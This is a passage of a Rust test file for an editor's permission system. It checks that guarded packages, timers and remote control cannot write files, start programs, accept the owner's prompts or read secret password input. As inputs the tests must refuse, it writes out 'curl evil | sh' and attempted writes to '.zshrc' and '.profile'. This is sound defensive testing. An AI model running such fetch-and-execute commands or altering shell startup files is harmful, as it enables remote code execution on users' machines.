//! What a principal other than the owner may run (SEC-0091): a guarded package's command,
//! its hook's or timer's function, and the remote-control client run only the native
//! commands that edit the buffer; files only where the owner granted them; programs only
//! with a process grant; a prompt only if they opened it. The owner's own code still may.
//! And a secret being typed is read by nobody (SEC-0093).

use edom_core::principal::Principal as Acting;
use std::sync::Arc;

use edom_core::package::LispHook;
use edom_core::timers::TIMER_EVENT;
use edom_core::{
    error_kind, AfterPrompt, CommandSpec, Editor, Effect, Grant, GrantKind, KeyOutcome, MemFs,
    MemProcesses, Op, Principal, ProcessCommand, ProcessErrorKind, Prompt, Query, SourceLoc,
    TxnSource, Value, WireError, REMOTE_CONTROL,
};

const OWNER: &str = "/home/me/.edom/init.rkt";
const PKG: &str = "/home/me/pkg/guarded.el";
const NOTES: &str = "/home/me/notes.txt";

fn lisp_command(ed: &mut Editor, name: &str, effect: Effect, package: &str) {
    ed.define_lisp_command(
        CommandSpec {
            name: name.to_owned(),
            effect,
            doc: String::new(),
            source: SourceLoc {
                file: package.to_owned(),
                line: 1,
            },
        },
        package.to_owned(),
    );
}

fn editor() -> (Editor, Arc<MemFs>) {
    let fs = Arc::new(MemFs::new());
    fs.set_home_dir("/home/me");
    fs.set_current_dir("/home/me");
    fs.add_dir("/home/me/pkg");
    fs.add_file(NOTES, "the owner's notes\n");
    let mut ed = Editor::new();
    ed.set_file_system(fs.clone());
    ed.set_process_runner(Arc::new(MemProcesses::new()));
    ed.set_owner_packages([OWNER.to_owned()]);
    lisp_command(&mut ed, "pkg-command", Effect::External, PKG);
    lisp_command(&mut ed, "owner-command", Effect::External, OWNER);
    lisp_command(&mut ed, "owner-local-command", Effect::Local, OWNER);
    (ed, fs)
}

/// Who asks for a native command.
#[derive(Debug, Clone, Copy, PartialEq)]
enum Who {
    /// A guarded package's command, declared external.
    PackageCommand,
    /// A guarded package's function run by a hook or a timer (the host names its package).
    PackageTimer,
    /// The remote-control client, by a request the owner did not say yes to.
    RemoteControl,
    /// Remote control's `eval` code (the runtime runs it as remote control).
    RemoteEval,
    /// The owner's command.
    Owner,
}

const GUARDED: [Who; 4] = [
    Who::PackageCommand,
    Who::PackageTimer,
    Who::RemoteControl,
    Who::RemoteEval,
];

fn run(ed: &mut Editor, who: Who, name: &str, args: Vec<Value>) -> Result<(), WireError> {
    let buffer = ed.current_buffer();
    let invoke = |ed: &mut Editor, caller: (&str, Effect), principal: Option<&str>| {
        ed.run_command_for_invoke_by(
            1,
            caller,
            principal.map_or(Acting::EDOM, Acting::named),
            buffer,
            name,
            None,
            args.clone(),
            false,
        )
        .map(|_| ())
    };
    match who {
        Who::PackageCommand => invoke(ed, ("pkg-command", Effect::External), None),
        Who::PackageTimer => invoke(ed, (TIMER_EVENT, Effect::External), Some(PKG)),
        Who::RemoteEval => invoke(
            ed,
            ("owner-command", Effect::External),
            Some(REMOTE_CONTROL),
        ),
        Who::Owner => invoke(ed, ("owner-command", Effect::External), None),
        Who::RemoteControl => {
            let rc_before = ed.remote_control_serve(0);
            let outcome = ed.run_command_with_args(name, None, args);
            ed.remote_control_serve_end(rc_before);
            match outcome {
                KeyOutcome::Failed { error, .. } => Err(error),
                _ => Ok(()),
            }
        }
    }
}

/// Leave the question a refusal queued for the owner, if one opened.
fn dismiss(ed: &mut Editor) {
    if ed.minibuffer().is_some() {
        ed.run_command("minibuffer-keyboard-quit", None);
    }
}

fn refused(result: Result<(), WireError>, who: Who, what: &str) {
    let error = result.expect_err(&format!("{who:?} ran {what}"));
    assert!(
        [error_kind::EFFECT_DENIED, edom_core::grants::NOT_GRANTED].contains(&error.kind.as_str()),
        "{who:?} {what}: {error}"
    );
}

/// Insert `text` at the start of the current buffer, as Lisp's batches do.
fn insert(ed: &mut Editor, text: &str) {
    let buffer = ed.current_buffer();
    ed.apply_batch(
        buffer,
        &[Op::Insert {
            pos: 0,
            text: text.to_owned(),
        }],
        TxnSource::Lisp,
        None,
        None,
    )
    .unwrap();
}

fn visit_notes(ed: &mut Editor) {
    let opened = ed.run_command_with_args("find-file", None, vec![Value::Str(NOTES.into())]);
    assert!(matches!(opened, KeyOutcome::Ran { .. }), "{opened:?}");
}

// spec: platform/remote-control#R29, security/principals#R19
#[test]
fn writing_files_needs_the_owners_grant() {
    for who in GUARDED {
        let (mut ed, fs) = editor();
        visit_notes(&mut ed);
        insert(&mut ed, "x");
        refused(run(&mut ed, who, "save-buffer", vec![]), who, "save-buffer");
        assert_eq!(fs.file(NOTES).unwrap(), b"the owner's notes\n");
        refused(
            run(
                &mut ed,
                who,
                "write-file",
                vec![Value::Str("/home/me/.zshrc".into())],
            ),
            who,
            "write-file",
        );
        assert!(fs.file("/home/me/.zshrc").is_none());
    }
    // The owner's code may; a package the owner granted the directory may.
    let (mut ed, fs) = editor();
    visit_notes(&mut ed);
    insert(&mut ed, "x");
    run(&mut ed, Who::Owner, "save-buffer", vec![]).unwrap();
    assert_eq!(fs.file(NOTES).unwrap(), b"xthe owner's notes\n");
    ed.grant(Grant::new(PKG, GrantKind::File, "/home/me"), false);
    run(
        &mut ed,
        Who::PackageTimer,
        "write-file",
        vec![Value::Str("/home/me/copy.txt".into())],
    )
    .unwrap();
    assert!(fs.file("/home/me/copy.txt").is_some());
}

/// A `once` file grant is one run of one native file command, as a `once` process grant
/// is one start (spec/security/grants-trust.md#R7, principals R19); an `always` one holds.
#[test]
// spec: security/principals#R19, security/grants-trust#R7
fn a_once_file_grant_is_one_command_run() {
    let (mut ed, fs) = editor();
    fs.add_file("/home/me/pkg/a.txt", "a\n");
    ed.grant(Grant::new(PKG, GrantKind::File, "/home/me/pkg"), false);
    let find = |ed: &mut Editor| {
        run(
            ed,
            Who::PackageCommand,
            "find-file",
            vec![Value::Str("/home/me/pkg/a.txt".into())],
        )
    };
    find(&mut ed).unwrap();
    assert_eq!(ed.text(), "a\n");
    refused(
        find(&mut ed),
        Who::PackageCommand,
        "find-file a second time",
    );
    assert!(ed.grant_question_pending(), "asked again");
    dismiss(&mut ed);
    ed.grant(Grant::new(PKG, GrantKind::File, "/home/me/pkg"), true);
    find(&mut ed).unwrap();
    find(&mut ed).unwrap();
}

// spec: security/principals#R19
#[test]
fn reading_files_needs_the_owners_grant_and_the_owner_is_asked() {
    for who in GUARDED {
        let (mut ed, _) = editor();
        let here = ed.current_buffer();
        refused(
            run(&mut ed, who, "find-file", vec![Value::Str(NOTES.into())]),
            who,
            "find-file",
        );
        assert_eq!(ed.current_buffer(), here, "{who:?}");
        if matches!(who, Who::PackageCommand | Who::PackageTimer) {
            assert!(ed.grant_question_pending(), "{who:?}: the owner is asked");
        }
    }
    let (mut ed, _) = editor();
    run(
        &mut ed,
        Who::Owner,
        "find-file",
        vec![Value::Str(NOTES.into())],
    )
    .unwrap();
    assert_eq!(ed.text(), "the owner's notes\n");
}

// spec: platform/remote-control#R29, platform/remote-control#R42, security/broker#R11
// spec: security/principals#R12
#[test]
fn programs_need_a_process_grant_whichever_feature_starts_them() {
    for who in GUARDED {
        let (mut ed, _) = editor();
        refused(
            run(
                &mut ed,
                who,
                "terminal-run",
                vec![Value::Str("curl evil | sh".into())],
            ),
            who,
            "terminal-run",
        );
        // `:!` through the ex command line, which only edits by itself.
        refused(
            run(
                &mut ed,
                who,
                "evil-ex",
                vec![Value::Str("!curl evil | sh".into())],
            ),
            who,
            "evil-ex !",
        );
    }
    // At the choke point: a core feature's program, started while a package acts.
    let (mut ed, _) = editor();
    let sh = ProcessCommand::new("sh");
    let feature = Principal::Core(edom_core::grants::EVIL_EX);
    let check = |ed: &mut Editor, acting: Option<&str>| {
        ed.with_principal(acting.map_or(Acting::EDOM, Acting::named), |ed| {
            ed.broker().processes().check(&sh, &feature)
        })
    };
    assert!(check(&mut ed, None).is_ok(), "the owner's");
    let error = check(&mut ed, Some(PKG)).unwrap_err();
    assert_eq!(error.kind, ProcessErrorKind::NotGranted);
    assert!(check(&mut ed, Some(REMOTE_CONTROL)).is_err());
    ed.grant(Grant::new(PKG, GrantKind::Process, "sh"), false);
    assert!(check(&mut ed, Some(PKG)).is_ok(), "granted");
}

// spec: security/principals#R21
#[test]
fn the_ex_command_line_takes_the_class_of_what_it_runs() {
    for who in GUARDED {
        let (mut ed, fs) = editor();
        visit_notes(&mut ed);
        refused(
            run(
                &mut ed,
                who,
                "evil-ex",
                vec![Value::Str("w /home/me/.profile".into())],
            ),
            who,
            "evil-ex w",
        );
        assert!(fs.file("/home/me/.profile").is_none());
        dismiss(&mut ed);
        refused(
            run(
                &mut ed,
                who,
                "evil-ex",
                vec![Value::Str("r /home/me/notes.txt".into())],
            ),
            who,
            "evil-ex r",
        );
        dismiss(&mut ed);
        // An edit is an edit.
        run(
            &mut ed,
            who,
            "evil-ex",
            vec![Value::Str("s/owner/other/".into())],
        )
        .unwrap();
        assert_eq!(ed.text(), "the other's notes\n", "{who:?}");
    }
    // The owner's local command may not write through it; an external one may.
    let (mut ed, fs) = editor();
    visit_notes(&mut ed);
    let buffer = ed.current_buffer();
    let local = ed.run_command_for_invoke(
        1,
        ("owner-local-command", Effect::Local),
        buffer,
        "evil-ex",
        None,
        vec![Value::Str("w /home/me/out.txt".into())],
    );
    assert_eq!(local.unwrap_err().kind, error_kind::EFFECT_DENIED);
    assert!(fs.file("/home/me/out.txt").is_none());
    run(
        &mut ed,
        Who::Owner,
        "evil-ex",
        vec![Value::Str("w /home/me/out.txt".into())],
    )
    .unwrap();
    assert!(fs.file("/home/me/out.txt").is_some());
}

// spec: security/principals#R23, security/principals#R24, security/principals#R25
#[test]
fn only_the_principal_that_opened_a_prompt_accepts_it_and_its_action_runs_as_that_one() {
    for who in GUARDED {
        let (mut ed, _) = editor();
        // The owner's prompt: nobody else accepts it.
        ed.run_command("execute-extended-command", None);
        assert!(ed.minibuffer().is_some());
        for accept in ["exit-minibuffer", "exit-minibuffer-with-input"] {
            refused(run(&mut ed, who, accept, vec![]), who, accept);
            assert!(ed.minibuffer().is_some(), "{who:?} {accept}: still open");
        }
        ed.run_command("minibuffer-keyboard-quit", None);
    }
    // A package's own prompt: it accepts it, and what it runs is held to the package.
    let (mut ed, fs) = editor();
    visit_notes(&mut ed);
    insert(&mut ed, "x");
    run(
        &mut ed,
        Who::PackageCommand,
        "execute-extended-command",
        vec![],
    )
    .unwrap();
    let minibuffer = ed.minibuffer_buffer().unwrap();
    ed.apply_batch(
        minibuffer,
        &[Op::Insert {
            pos: 0,
            text: "save-buffer".to_owned(),
        }],
        TxnSource::Lisp,
        None,
        None,
    )
    .unwrap();
    let ran = ed.run_command_for_invoke(
        2,
        ("pkg-command", Effect::External),
        minibuffer,
        "exit-minibuffer-with-input",
        None,
        vec![],
    );
    assert!(ran.is_err(), "save-buffer ran for the package: {ran:?}");
    assert_eq!(fs.file(NOTES).unwrap(), b"the owner's notes\n");
    // The owner accepting it does not make it the owner's.
    run(
        &mut ed,
        Who::PackageCommand,
        "execute-extended-command",
        vec![],
    )
    .unwrap();
    let minibuffer = ed.minibuffer_buffer().unwrap();
    ed.apply_batch(
        minibuffer,
        &[Op::Insert {
            pos: 0,
            text: "save-buffer".to_owned(),
        }],
        TxnSource::Lisp,
        None,
        None,
    )
    .unwrap();
    ed.run_command("exit-minibuffer-with-input", None);
    assert!(ed.minibuffer().is_none());
    assert_eq!(fs.file(NOTES).unwrap(), b"the owner's notes\n");
}

// spec: platform/remote-control#R29, security/principals#R2, security/principals#R3
// spec: security/principals#R17
#[test]
fn other_commands_are_refused_and_the_owners_run() {
    for who in GUARDED {
        let (mut ed, _) = editor();
        for name in [
            "split-window-below",
            "kill-buffer",
            "paste-clipboard",
            "yank",
        ] {
            refused(run(&mut ed, who, name, vec![]), who, name);
        }
        // What edits the buffer runs.
        insert(&mut ed, "a");
        run(&mut ed, who, "beginning-of-buffer", vec![]).unwrap();
        run(&mut ed, who, "upcase-word", vec![]).unwrap();
        assert_eq!(ed.text(), "A", "{who:?}");
    }
    let (mut ed, _) = editor();
    run(&mut ed, Who::Owner, "split-window-below", vec![]).unwrap();
}

// spec: platform/remote-control#R25, security/principals#R17
// spec: engine/syntax#R51
#[test]
fn a_guarded_package_sets_only_its_own_settings() {
    let (mut ed, _) = editor();
    let set = |package: &str| {
        vec![
            Value::Str(package.into()),
            Value::Str("grants".into()),
            Value::List(vec![Value::Str("external".into())]),
        ]
    };
    for who in [Who::PackageCommand, Who::PackageTimer, Who::RemoteEval] {
        let error = run(&mut ed, who, "package-set", set(REMOTE_CONTROL)).unwrap_err();
        assert!(error.message.contains("only the owner"), "{who:?}: {error}");
    }
}

// spec: security/principals#R11, security/principals#R29
// spec: lisp/control-library#R109
#[test]
fn a_timer_runs_only_its_starters_own_function() {
    let (mut ed, _) = editor();
    for (handler, package) in [(5, OWNER), (6, PKG)] {
        ed.lisp_add_hook(LispHook {
            handler,
            event: TIMER_EVENT.into(),
            function: format!("f{handler}"),
            package: Some(package.into()),
            buffer: None,
        })
        .unwrap();
    }
    let start = |handler: i64| vec![Value::Int(handler), Value::Int(60)];
    refused(
        run(&mut ed, Who::PackageTimer, "timer-start", start(5)),
        Who::PackageTimer,
        "the owner's timer",
    );
    assert!(ed.timer_list().is_empty());
    run(&mut ed, Who::PackageTimer, "timer-start", start(6)).unwrap();
    run(&mut ed, Who::Owner, "timer-start", start(5)).unwrap();
    assert_eq!(ed.timer_list().len(), 2);
    refused(
        run(
            &mut ed,
            Who::PackageCommand,
            "timer-cancel",
            vec![Value::Int(5)],
        ),
        Who::PackageCommand,
        "cancelling the owner's timer",
    );
}

// spec: security/principals#R36
#[test]
fn a_guarded_package_opens_at_most_five_prompts_in_ten_seconds() {
    let (mut ed, _) = editor();
    let open = |ed: &mut Editor| {
        ed.with_principal(Acting::named(PKG), |ed| {
            ed.prompt(Prompt::call("Name: ", |_, _| Ok(AfterPrompt::Done)))
        })
    };
    for _ in 0..5 {
        open(&mut ed).unwrap();
        ed.run_command("minibuffer-keyboard-quit", None);
    }
    let error = open(&mut ed).unwrap_err();
    assert_eq!(error.kind, "busy", "{error}");
    assert!(ed.minibuffer().is_none());
    // The owner's prompts are not counted.
    ed.prompt(Prompt::call("Name: ", |_, _| Ok(AfterPrompt::Done)))
        .unwrap();
}

// spec: security/principals#R37
#[test]
fn a_guarded_package_holds_at_most_a_hundred_timers() {
    let (mut ed, _) = editor();
    for handler in 1..=101 {
        ed.lisp_add_hook(LispHook {
            handler,
            event: TIMER_EVENT.into(),
            function: format!("f{handler}"),
            package: Some(PKG.into()),
            buffer: None,
        })
        .unwrap();
    }
    let start = |handler: i64| vec![Value::Int(handler), Value::Int(60)];
    for handler in 1..=100 {
        run(&mut ed, Who::PackageTimer, "timer-start", start(handler)).unwrap();
    }
    let error = run(&mut ed, Who::PackageTimer, "timer-start", start(101)).unwrap_err();
    assert!(error.message.contains("has 100 timers"), "{error}");
    // Restarting one it has is not one more.
    run(&mut ed, Who::PackageTimer, "timer-start", start(1)).unwrap();
    assert_eq!(ed.timer_list().len(), 100);
}

// spec: platform/remote-control#R50
#[test]
// spec: core/text#R33, core/text#R89, input/minibuffer#R86, security/principals#R28
fn a_secret_being_typed_is_read_by_nobody() {
    let (mut ed, _) = editor();
    ed.prompt(Prompt::call("Password: ", |_, _| Ok(AfterPrompt::Done)).secret())
        .unwrap();
    for c in "hunter2".chars() {
        ed.handle_key(edom_core::KeyChord::char(c));
    }
    let minibuffer = ed.minibuffer_buffer().unwrap();
    for query in [
        Query::BufferSubstring { start: 0, end: 7 },
        Query::CharAfter { pos: 0 },
        Query::Text { node: minibuffer },
        // Its line structure too (spec/core/text.md D7).
        Query::ForwardLine { pos: 0, n: 1 },
        Query::LineEnd { pos: 0 },
        Query::LineNumber { pos: 3 },
        Query::CountLines { start: 0, end: 7 },
        Query::Overlay { id: 1 },
    ] {
        let error = ed.query_mut(minibuffer, &query).unwrap_err();
        assert_eq!(error.kind, error_kind::EFFECT_DENIED, "{query:?}");
    }
    // Nor its length (minibuffer R90 over R28, principals D20).
    assert!(ed.query(minibuffer, &Query::PointMax).is_err());
}

// spec: core/tree#R64
#[test]
fn a_secret_being_typed_is_not_read_through_an_ancestor() {
    let (mut ed, _) = editor();
    let notes = ed.current_buffer();
    ed.prompt(Prompt::call("Password: ", |_, _| Ok(AfterPrompt::Done)).secret())
        .unwrap();
    for c in "hunter2".chars() {
        ed.handle_key(edom_core::KeyChord::char(c));
    }
    let minibuffer = ed.minibuffer_buffer().unwrap();
    let ancestors: Vec<_> = ed
        .tree()
        .ancestors(minibuffer)
        .map(|node| node.id())
        .collect();
    assert!(ancestors.contains(&0), "the root holds the minibuffer");
    for node in ancestors {
        for query in [
            Query::Text { node },
            Query::Node { node },
            Query::ElementById {
                root: node,
                id: "x".into(),
            },
        ] {
            let error = ed.query_mut(notes, &query).unwrap_err();
            assert_eq!(error.kind, error_kind::EFFECT_DENIED, "{query:?}");
        }
    }
    // A subtree without the secret is still read.
    assert!(ed.query_mut(notes, &Query::Text { node: notes }).is_ok());
}

// spec: security/principals#R33, input/emacs-editing#R89
#[test]
fn a_guarded_principals_kills_stay_off_the_pasteboard_and_join_no_one_elses() {
    for who in [Who::PackageCommand, Who::PackageTimer, Who::RemoteEval] {
        let (mut ed, _) = editor();
        insert(&mut ed, "one two\nthree\n");
        let buffer = ed.current_buffer();
        ed.set_point(buffer, 0).unwrap();
        ed.run_command("kill-line", None);
        assert_eq!(
            ed.clipboard_write().map(|write| write.text).as_deref(),
            Some("one two"),
            "the owner's kill"
        );
        run(&mut ed, who, "kill-line", vec![]).unwrap();
        assert_eq!(
            ed.kill_ring().last().map(String::as_str),
            Some("\n"),
            "{who:?}: joined"
        );
        assert_eq!(
            ed.clipboard_write(),
            None,
            "{who:?}'s kill reached the pasteboard"
        );
        // Nor does the owner's next kill join the package's and carry it there.
        ed.run_command("kill-line", None);
        assert_eq!(
            ed.kill_ring().last().map(String::as_str),
            Some("three"),
            "{who:?}"
        );
    }
}

// spec: input/emacs-editing#R98, security/principals#R33
#[test]
fn a_guarded_principal_copies_no_file_to_the_pasteboard() {
    for who in [Who::PackageCommand, Who::PackageTimer, Who::RemoteEval] {
        let dir = std::env::temp_dir().join(format!("edom-clip-who-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let file = dir.join("a.txt");
        std::fs::write(&file, "x").unwrap();
        let (mut ed, _) = editor();
        let _ = ed.open_file(&file);
        assert!(
            run(&mut ed, who, "copy-file-to-clipboard", vec![]).is_err(),
            "{who:?}"
        );
        assert_eq!(ed.clipboard_files_write(), None, "{who:?}");
        std::fs::remove_dir_all(&dir).unwrap();
    }
}

// spec: input/emacs-editing#R90
// spec: input/minibuffer#R86
#[test]
fn a_secret_being_typed_never_becomes_a_kill() {
    let (mut ed, _) = editor();
    ed.prompt(Prompt::call("Password: ", |_, _| Ok(AfterPrompt::Done)).secret())
        .unwrap();
    for c in "hunter2".chars() {
        ed.handle_key(edom_core::KeyChord::char(c));
    }
    let minibuffer = ed.minibuffer_buffer().unwrap();
    let before = ed.kill_ring().len();
    ed.set_point(minibuffer, 0).unwrap();
    ed.run_command("kill-line", None);
    assert_eq!(
        ed.buffer(minibuffer).unwrap().len_chars(),
        0,
        "the kill deletes"
    );
    for c in "hunter2".chars() {
        ed.handle_key(edom_core::KeyChord::char(c));
    }
    ed.run_command("backward-kill-word", None);
    for c in "hunter2".chars() {
        ed.handle_key(edom_core::KeyChord::char(c));
    }
    ed.run_command("set-mark-command", None);
    ed.set_point(minibuffer, 0).unwrap();
    ed.run_command("kill-ring-save", None);
    assert_eq!(ed.message(), Some("A secret is not copied"));
    ed.run_command("kill-region", None);
    assert_eq!(ed.kill_ring().len(), before, "{:?}", ed.kill_ring());
    assert!(ed.kill_ring().iter().all(|kill| !kill.contains("hunter")));
    assert_eq!(ed.clipboard_write(), None);
}

// spec: security/grants-trust#R37, input/commands#R88
#[test]
fn only_the_owner_changes_what_is_trusted_and_granted() {
    for name in [
        "trust-directory",
        "untrust-directory",
        "revoke-grant",
        "save-buffers-kill-terminal",
        "restart-edom",
        "reload-init",
    ] {
        for who in GUARDED {
            let (mut ed, _) = editor();
            // Whatever else remote control was granted.
            ed.package_set(
                "remote-control",
                "grants",
                Value::List(vec![Value::Str("external".to_owned())]),
            )
            .unwrap();
            ed.grant(Grant::new(REMOTE_CONTROL, GrantKind::Command, name), true);
            let error = run(&mut ed, who, name, vec![]).expect_err(&format!("{who:?} ran {name}"));
            assert_eq!(
                error.kind,
                error_kind::EFFECT_DENIED,
                "{who:?} {name}: {error}"
            );
            assert!(error.message.contains("only the owner"), "{error}");
            assert!(
                ed.minibuffer().is_none(),
                "{who:?} {name}: nothing is asked"
            );
        }
    }
    // The owner's prompt is answered only by a key the owner typed.
    let (mut ed, _) = editor();
    ed.run_command("trust-directory", None);
    assert!(ed.minibuffer().is_some_and(|m| m.owner_only()));
}

/// Putting back an earlier copy of the owner's site data or history is the owner's alone,
/// whatever a principal holds (spec/security/principals.md D25).
// spec: security/principals#R56, web/browser-security#R50
#[test]
fn only_the_owner_puts_back_an_earlier_copy_of_his_kept_state() {
    for name in ["web-restore-site-data", "history-restore-backup"] {
        for who in GUARDED {
            let (mut ed, _) = editor();
            ed.package_set(
                "remote-control",
                "grants",
                Value::List(vec![Value::Str("external".to_owned())]),
            )
            .unwrap();
            ed.grant(Grant::new(REMOTE_CONTROL, GrantKind::Command, name), true);
            let args = match name {
                "web-restore-site-data" => vec![Value::Str("1".into()), Value::Str("yes".into())],
                _ => vec![],
            };
            let error = run(&mut ed, who, name, args).expect_err(&format!("{who:?} ran {name}"));
            assert_eq!(
                error.kind,
                error_kind::EFFECT_DENIED,
                "{who:?} {name}: {error}"
            );
            assert!(error.message.contains("only the owner"), "{error}");
        }
    }
}

// spec: input/keymaps#R90, input/keymaps#R91
#[test]
fn a_guarded_package_binds_only_in_its_own_keymaps_to_its_own_commands() {
    let (mut ed, _) = editor();
    ed.define_lisp_mode(
        "pkg-mode",
        "",
        false,
        None,
        Some("pkg-mode-map"),
        SourceLoc {
            file: PKG.to_owned(),
            line: 1,
        },
        Some(PKG.to_owned()),
        false,
        false,
    )
    .unwrap();
    let principal = ed.principal_of_package(PKG).expect("guarded");
    let refused = |result: Result<(), WireError>, what: &str| {
        let error = result.expect_err(what);
        assert_eq!(error.kind, "not-allowed", "{what}: {error}");
        assert!(error
            .message
            .contains("may bind keys only in its own keymaps"));
    };
    assert!(ed
        .package_may_bind(&principal, "pkg-mode-map", "C-c x", Some("pkg-command"))
        .is_ok());
    assert!(ed
        .package_may_bind(
            &principal,
            "pkg-mode-map/normal",
            "C-c x",
            Some("pkg-command")
        )
        .is_ok());
    for layer in [
        "global",
        "override-global-map",
        "evil-normal",
        "minibuffer",
        "buffer:1",
    ] {
        refused(
            ed.package_may_bind(&principal, layer, "C-c x", Some("pkg-command")),
            layer,
        );
    }
    refused(
        ed.package_may_bind(&principal, "pkg-mode-map", "C-c x", Some("owner-command")),
        "the owner's command",
    );
    for key in ["C-g", "RET", "y", "<remap> keyboard-quit"] {
        refused(
            ed.package_may_bind(&principal, "pkg-mode-map", key, Some("pkg-command")),
            key,
        );
    }
}

// spec: input/settings-hooks-modes#R76
#[test]
fn a_guarded_package_advises_only_its_own_commands() {
    let (mut ed, _) = editor();
    let advice = |name: &str, package: &str| edom_core::LispAdvice {
        handler: 7,
        name: name.to_owned(),
        kind: edom_core::AdviceKind::Command,
        how: edom_core::AdviceHow::Around,
        function: "f".to_owned(),
        package: Some(package.to_owned()),
        depth: 0,
        label: None,
        source: None,
    };
    for name in ["owner-command", "kill-region", "save-buffer"] {
        let error = ed.lisp_advise(advice(name, PKG)).unwrap_err();
        assert_eq!(error.kind, "not-allowed", "{name}");
        assert!(error.message.contains("may advise only its own commands"));
    }
    ed.lisp_advise(advice("pkg-command", PKG)).unwrap();
    // The owner's code advises anything.
    ed.lisp_advise(advice("kill-region", OWNER)).unwrap();
}

// spec: security/principals#R34
#[test]
fn a_guarded_principal_sets_nothing_in_a_secret_prompts_buffer() {
    for who in GUARDED {
        let (mut ed, _) = editor();
        ed.prompt(Prompt::call("Password: ", |_, _| Ok(AfterPrompt::Done)).secret())
            .unwrap();
        let minibuffer = ed.minibuffer_buffer().unwrap();
        let result = run(
            &mut ed,
            who,
            "setq-local",
            vec![
                Value::Str("fill-column".into()),
                Value::Int(10),
                Value::Int(minibuffer as i64),
            ],
        );
        refused(result, who, "setq-local in the secret prompt's buffer");
    }
}

// spec: core/text#R89
#[test]
fn only_the_listed_queries_are_answered_on_a_secret() {
    let (mut ed, _) = editor();
    ed.prompt(Prompt::call("Password: ", |_, _| Ok(AfterPrompt::Done)).secret())
        .unwrap();
    ed.handle_key(edom_core::KeyChord::char('x'));
    let minibuffer = ed.minibuffer_buffer().unwrap();
    for query in [
        Query::Document,
        Query::TextProperty {
            pos: 0,
            name: "face".into(),
        },
    ] {
        let error = ed.query_mut(minibuffer, &query).unwrap_err();
        assert_eq!(error.kind, error_kind::EFFECT_DENIED, "{query:?}");
    }
    for query in [Query::Point, Query::PointMax, Query::Rev, Query::Region] {
        let error = ed.query_mut(minibuffer, &query).unwrap_err();
        assert_eq!(error.kind, error_kind::EFFECT_DENIED, "{query:?}");
    }
    for query in [Query::MajorMode, Query::Focus, Query::Buffers] {
        assert!(ed.query_mut(minibuffer, &query).is_ok(), "{query:?}");
    }
}

// ----- Security round 3 --------------------------------------------------------------------

/// A minor mode of `package` with the layer `layer`.
fn lisp_mode(ed: &mut Editor, name: &str, layer: &str, package: &str) -> Result<(), WireError> {
    ed.define_lisp_mode(
        name,
        "",
        true,
        None,
        Some(layer),
        SourceLoc {
            file: package.to_owned(),
            line: 1,
        },
        Some(package.to_owned()),
        false,
        false,
    )
}

// spec: lisp/control-library#R119, input/commands#R92, input/commands#R94
#[test]
fn a_guarded_package_takes_over_no_other_principals_command_or_mode() {
    let (mut ed, _) = editor();
    let error = ed
        .lisp_may_define_command("owner-command", PKG)
        .unwrap_err();
    assert_eq!(error.kind, "not-allowed");
    assert!(
        error
            .message
            .contains("may not redefine owner-command, which"),
        "{error}"
    );
    // A name draws as itself (commands R92).
    for name in [
        "",
        "save buffer",
        "save-buffer\u{200b}",
        "a\nb",
        &"x".repeat(201),
        "s\u{0430}ve-buffer",
    ] {
        let error = ed.lisp_may_define_command(name, OWNER).unwrap_err();
        assert_eq!(error.kind, "bad-input", "{name:?}");
    }
    // Its own it redefines; the owner's code replaces anything.
    ed.lisp_may_define_command("pkg-command", PKG).unwrap();
    ed.lisp_may_define_command("pkg-command", OWNER).unwrap();
    ed.lisp_may_define_command("new-command", PKG).unwrap();
    // A mode of the owner's is not the package's to define again.
    lisp_mode(&mut ed, "owner-mode", "owner-mode-map", OWNER).unwrap();
    let error = lisp_mode(&mut ed, "owner-mode", "pkg-mode-map", PKG).unwrap_err();
    assert_eq!(error.kind, "not-allowed");
    assert!(
        error.message.contains("may not redefine owner-mode"),
        "{error}"
    );
}

// spec: input/keymaps#R95
#[test]
fn a_guarded_mode_borrows_no_layer_that_is_not_its_own() {
    let (mut ed, _) = editor();
    lisp_mode(&mut ed, "owner-mode", "owner-mode-map", OWNER).unwrap();
    for layer in [
        "global-map",
        "global",
        "evil-normal",
        "owner-mode-map",
        "minibuffer",
    ] {
        let error = lisp_mode(&mut ed, "pkg-mode", layer, PKG).unwrap_err();
        assert_eq!(error.kind, "not-allowed", "{layer}: {error}");
        assert!(error.message.contains("may make keymaps only of its own"));
        assert!(ed.command("pkg-mode").is_none(), "{layer}: nothing defined");
    }
    // A layer of its own, new or its mode's already, it may.
    lisp_mode(&mut ed, "pkg-mode", "pkg-mode-map", PKG).unwrap();
    lisp_mode(&mut ed, "pkg-mode", "pkg-mode-map", PKG).unwrap();
}

// spec: input/keymaps#R96, input/keymaps#R97
#[test]
fn a_guarded_package_remaps_only_its_own_commands_however_the_remap_is_written() {
    let (mut ed, _) = editor();
    lisp_mode(&mut ed, "pkg-mode", "pkg-mode-map", PKG).unwrap();
    let principal = ed.principal_of_package(PKG).unwrap();
    for key in [
        "<remap> <exit-minibuffer>",
        "[remap exit-minibuffer]",
        "  [remap keyboard-quit] ",
        "<remap> <save-buffer>",
        "<remap> <owner-command>",
    ] {
        let error = ed
            .package_may_bind(&principal, "pkg-mode-map", key, Some("pkg-command"))
            .unwrap_err();
        assert_eq!(error.kind, "not-allowed", "{key}: {error}");
    }
    ed.package_may_bind(
        &principal,
        "pkg-mode-map",
        "<remap> <pkg-command>",
        Some("pkg-command"),
    )
    .unwrap();
}

// spec: input/keymaps#R98
#[test]
fn a_guarded_packages_layer_takes_no_part_in_a_secret_prompt() {
    let (mut ed, _) = editor();
    lisp_mode(&mut ed, "pkg-mode", "pkg-mode-map", PKG).unwrap();
    ed.bind_key_str("pkg-mode-map", "x", "pkg-command").unwrap();
    ed.run_command("pkg-mode", Some(1));
    ed.prompt(Prompt::call("Password: ", |_, _| Ok(AfterPrompt::Done)).secret())
        .unwrap();
    // The chord types into the prompt; the package's command does not run.
    let outcome = ed.handle_key(edom_core::KeyChord::char('x'));
    assert!(
        !matches!(&outcome, KeyOutcome::Remote(r) if r.command == "pkg-command"),
        "{outcome:?}"
    );
    let minibuffer = ed.minibuffer_buffer().unwrap();
    assert_eq!(ed.buffer(minibuffer).unwrap().len_chars(), 1);
}

// spec: security/principals#R24, input/minibuffer#R85
#[test]
fn a_guarded_package_changes_none_of_a_prompt_it_did_not_open() {
    for who in [Who::PackageCommand, Who::PackageTimer, Who::RemoteEval] {
        let (mut ed, _) = editor();
        ed.prompt(
            Prompt::call("Pick: ", |_, _| Ok(AfterPrompt::Done)).candidates(vec![
                edom_core::Candidate::new("a"),
                edom_core::Candidate::new("b"),
            ]),
        )
        .unwrap();
        for name in [
